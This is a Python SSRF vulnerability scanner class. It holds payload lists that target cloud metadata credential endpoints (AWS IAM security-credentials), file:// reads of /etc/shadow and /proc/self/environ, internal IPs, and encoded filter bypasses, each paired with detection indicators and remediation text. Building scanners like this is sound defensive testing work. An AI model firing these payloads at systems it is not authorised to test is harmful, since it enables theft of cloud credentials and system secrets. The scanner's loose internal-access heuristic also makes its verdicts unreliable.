"""
Server-Side Request Forgery (SSRF) vulnerability scanner.

Detects unauthorized internal network access and cloud metadata exposure.
"""

import re
from typing import List, Optional
from urllib.parse import urlparse, urljoin
from loguru import logger
from src.scanners.base_scanner import (
    BaseScanner, ScanTarget, VulnerabilityResult,
    VulnerabilityType, Severity
)


class SSRFScanner(BaseScanner):
    """
    Production SSRF scanner for server-side request forgery detection.
    
    Detects:
    - Internal network access (localhost, private IPs)
    - Cloud metadata endpoint access (AWS, GCP, Azure)
    - File protocol access
    - DNS rebinding indicators
    """
    
    vulnerability_type = VulnerabilityType.SSRF
    
    # URL-related parameter patterns
    URL_PATTERNS = [
        r'(?i).*url.*',
        r'(?i).*uri.*',
        r'(?i).*path.*',
        r'(?i).*dest.*',
        r'(?i).*redirect.*',
        r'(?i).*link.*',
        r'(?i).*src.*',
        r'(?i).*source.*',
        r'(?i).*file.*',
        r'(?i).*fetch.*',
        r'(?i).*load.*',
        r'(?i).*target.*',
        r'(?i).*page.*',
        r'(?i).*image.*',
        r'(?i).*proxy.*',
    ]
    
    # Internal network targets
    INTERNAL_TARGETS = [
        # Localhost variants
        {"url": "http://127.0.0.1", "name": "localhost"},
        {"url": "http://localhost", "name": "localhost"},
        {"url": "http://[::1]", "name": "IPv6 localhost"},
        {"url": "http://0.0.0.0", "name": "0.0.0.0"},
        {"url": "http://127.0.0.1:80", "name": "localhost:80"},
        {"url": "http://127.0.0.1:443", "name": "localhost:443"},
        {"url": "http://127.0.0.1:8080", "name": "localhost:8080"},
        {"url": "http://127.0.0.1:22", "name": "localhost SSH"},
        
        # Private IP ranges
        {"url": "http://10.0.0.1", "name": "10.x.x.x network"},
        {"url": "http://172.16.0.1", "name": "172.16.x.x network"},
        {"url": "http://192.168.0.1", "name": "192.168.x.x network"},
        {"url": "http://192.168.1.1", "name": "common router"},
    ]
    
    # Cloud metadata endpoints
    CLOUD_METADATA = [
        # AWS
        {
            "url": "http://169.254.169.254/latest/meta-data/",
            "cloud": "AWS",
            "indicators": ["ami-id", "instance-id", "iam", "security-credentials"]
        },
        {
            "url": "http://169.254.169.254/latest/user-data/",
            "cloud": "AWS",
            "indicators": ["#!/", "cloud-init"]
        },
        {
            "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "cloud": "AWS",
            "indicators": ["AccessKeyId", "SecretAccessKey"]
        },
        
        # GCP
        {
            "url": "http://metadata.google.internal/computeMetadata/v1/",
            "cloud": "GCP",
            "indicators": ["project", "instance", "attributes"],
            "headers": {"Metadata-Flavor": "Google"}
        },
        {
            "url": "http://169.254.169.254/computeMetadata/v1/",
            "cloud": "GCP",
            "indicators": ["project", "instance"],
            "headers": {"Metadata-Flavor": "Google"}
        },
        
        # Azure
        {
            "url": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
            "cloud": "Azure",
            "indicators": ["compute", "network", "subscriptionId"],
            "headers": {"Metadata": "true"}
        },
        
        # DigitalOcean
        {
            "url": "http://169.254.169.254/metadata/v1/",
            "cloud": "DigitalOcean",
            "indicators": ["droplet_id", "hostname", "region"]
        },
        
        # Kubernetes
        {
            "url": "https://kubernetes.default.svc/",
            "cloud": "Kubernetes",
            "indicators": ["apiVersion", "kind", "paths"]
        },
    ]
    
    # File protocol payloads
    FILE_PAYLOADS = [
        {"url": "file:///etc/passwd", "indicator": "root:"},
        {"url": "file:///etc/hosts", "indicator": "localhost"},
        {"url": "file:///etc/shadow", "indicator": "root:"},
        {"url": "file:///proc/self/environ", "indicator": "PATH="},
        {"url": "file:///proc/version", "indicator": "Linux"},
        {"url": "file://C:/Windows/win.ini", "indicator": "[fonts]"},
    ]
    
    # Bypass techniques
    BYPASS_PAYLOADS = [
        # IP encoding
        "http://2130706433",  # 127.0.0.1 as decimal
        "http://0x7f000001",  # 127.0.0.1 as hex
        "http://017700000001",  # 127.0.0.1 as octal
        "http://127.1",
        "http://127.0.1",
        
        # URL encoding
        "http://127.0.0.1%00",
        "http://127.0.0.1#",
        
        # DNS-based
        "http://localtest.me",  # Resolves to 127.0.0.1
        "http://spoofed.burpcollaborator.net",
    ]
    
    async def scan(self, target: ScanTarget) -> List[VulnerabilityResult]:
        """Execute SSRF vulnerability scan."""
        
        logger.info(f"SSRF scan: {target.url}")
        
        results = []
        parameters = target.get_all_parameters()
        
        # Find URL-like parameters
        url_params = self._identify_url_parameters(parameters, target)
        
        if not url_params:
            logger.debug("No URL-like parameters identified")
            return results
        
        for param in url_params:
            # Test internal network access
            result = await self._test_internal_access(target, param)
            if result:
                results.append(result)
                continue
            
            # Test cloud metadata
            result = await self._test_cloud_metadata(target, param)
            if result:
                results.append(result)
                continue
            
            # Test file protocol
            result = await self._test_file_protocol(target, param)
            if result:
                results.append(result)
                continue
            
            # Test bypass techniques
            result = await self._test_bypasses(target, param)
            if result:
                results.append(result)
        
        logger.info(f"SSRF scan complete: {len(results)} findings")
        return results
    
    def _identify_url_parameters(self, parameters, target: ScanTarget) -> List:
        """Identify parameters that might accept URLs."""
        
        url_params = []
        
        for param in parameters:
            # Check parameter name
            for pattern in self.URL_PATTERNS:
                if re.match(pattern, param.name):
                    url_params.append(param)
                    break
            else:
                # Check if value looks like URL
                value = str(param.value)
                if value.startswith(('http://', 'https://', '/', '//')):
                    url_params.append(param)
        
        return url_params
    
    async def _test_internal_access(
        self,
        target: ScanTarget,
        param
    ) -> Optional[VulnerabilityResult]:
        """Test for internal network access."""
        
        for internal in self.INTERNAL_TARGETS:
            response = await self.send_payload(
                target, param.name, internal["url"], param.location
            )
            
            status = response.get("status_code")
            body = response.get("body", "")
            error = response.get("error", "")
            
            # Skip if connection failed (expected for most internal targets)
            if status == 0 and "Connection" in error:
                continue
            
            # Check for successful internal access
            if status in [200, 301, 302, 403] and len(body) > 50:
                # Verify it's accessing internal resource
                if self._indicates_internal_access(body, internal["url"]):
                    return self.create_result(
                        target=target,
                        parameter=param.name,
                        payload=internal["url"],
                        response=response,
                        severity=Severity.HIGH,
                        confidence=0.85,
                        title=f"SSRF: Internal Network Access via {param.name}",
                        description=(
                            f"The parameter '{param.name}' allows access to internal network "
                            f"resources ({internal['name']}). This can be exploited to scan "
                            f"internal networks, access internal services, or bypass firewalls."
                        ),
                        indicator=f"Accessed {internal['name']}",
                        remediation=(
                            "Validate and sanitize URL inputs. Use allowlists for permitted "
                            "domains. Block requests to private IP ranges. Implement network "
                            "segmentation."
                        ),
                        cvss_score=8.6,
                        cwe_id="CWE-918"
                    )
        
        return None
    
    async def _test_cloud_metadata(
        self,
        target: ScanTarget,
        param
    ) -> Optional[VulnerabilityResult]:
        """Test for cloud metadata endpoint access."""
        
        for metadata in self.CLOUD_METADATA:
            response = await self.send_payload(
                target, param.name, metadata["url"], param.location
            )
            
            body = response.get("body", "")
            status = response.get("status_code")
            
            if status == 200:
                # Check for metadata indicators
                indicators_found = []
                for indicator in metadata.get("indicators", []):
                    if indicator.lower() in body.lower():
                        indicators_found.append(indicator)
                
                if indicators_found:
                    return self.create_result(
                        target=target,
                        parameter=param.name,
                        payload=metadata["url"],
                        response=response,
                        severity=Severity.CRITICAL,
                        confidence=0.95,
                        title=f"SSRF: {metadata['cloud']} Metadata Exposure via {param.name}",
                        description=(
                            f"The parameter '{param.name}' allows access to {metadata['cloud']} "
                            f"cloud metadata endpoint. This can expose IAM credentials, "
                            f"instance configuration, and sensitive cloud infrastructure data."
                        ),
                        indicator=f"Found: {', '.join(indicators_found)}",
                        remediation=(
                            "Block access to cloud metadata IPs (169.254.169.254). "
                            "Use IMDSv2 (token-based) on AWS. Implement strict URL validation."
                        ),
                        cvss_score=9.8,
                        cwe_id="CWE-918"
                    )
        
        return None
    
    async def _test_file_protocol(
        self,
        target: ScanTarget,
        param
    ) -> Optional[VulnerabilityResult]:
        """Test for file:// protocol access."""
        
        for file_payload in self.FILE_PAYLOADS:
            response = await self.send_payload(
                target, param.name, file_payload["url"], param.location
            )
            
            body = response.get("body", "")
            
            if file_payload["indicator"] in body:
                return self.create_result(
                    target=target,
                    parameter=param.name,
                    payload=file_payload["url"],
                    response=response,
                    severity=Severity.CRITICAL,
                    confidence=0.95,
                    title=f"SSRF: Local File Read via {param.name}",
                    description=(
                        f"The parameter '{param.name}' allows reading local files "
                        f"through the file:// protocol. Sensitive system files can be exposed."
                    ),
                    indicator=f"File content indicator: {file_payload['indicator']}",
                    remediation=(
                        "Block file:// protocol. Use strict URL scheme validation "
                        "(only allow http/https)."
                    ),
                    cvss_score=9.1,
                    cwe_id="CWE-918"
                )
        
        return None
    
    async def _test_bypasses(
        self,
        target: ScanTarget,
        param
    ) -> Optional[VulnerabilityResult]:
        """Test SSRF filter bypass techniques."""
        
        for bypass_url in self.BYPASS_PAYLOADS:
            response = await self.send_payload(
                target, param.name, bypass_url, param.location
            )
            
            status = response.get("status_code")
            body = response.get("body", "")
            
            if status in [200, 301, 302] and len(body) > 100:
                if self._indicates_internal_access(body, bypass_url):
                    return self.create_result(
                        target=target,
                        parameter=param.name,
                        payload=bypass_url,
                        response=response,
                        severity=Severity.HIGH,
                        confidence=0.80,
                        title=f"SSRF via Filter Bypass: {param.name}",
                        description=(
                            f"The parameter '{param.name}' is vulnerable to SSRF using "
                            f"filter bypass techniques. Standard protections were circumvented."
                        ),
                        indicator=f"Bypass payload succeeded: {bypass_url}",
                        remediation=(
                            "Implement robust URL parsing. Resolve hostnames before validation. "
                            "Block all private IP ranges including encoded variants."
                        ),
                        cvss_score=8.2,
                        cwe_id="CWE-918"
                    )
        
        return None
    
    def _indicates_internal_access(self, body: str, url: str) -> bool:
        """Check if response indicates successful internal access."""
        
        # Check for common internal service indicators
        internal_indicators = [
            "<!DOCTYPE", "<html", "nginx", "apache", "tomcat",
            "IIS", "Server:", "X-Powered-By", "Content-Type",
            "{", "[", "<?xml"
        ]
        
        for indicator in internal_indicators:
            if indicator.lower() in body.lower():
                return True
        
        return False
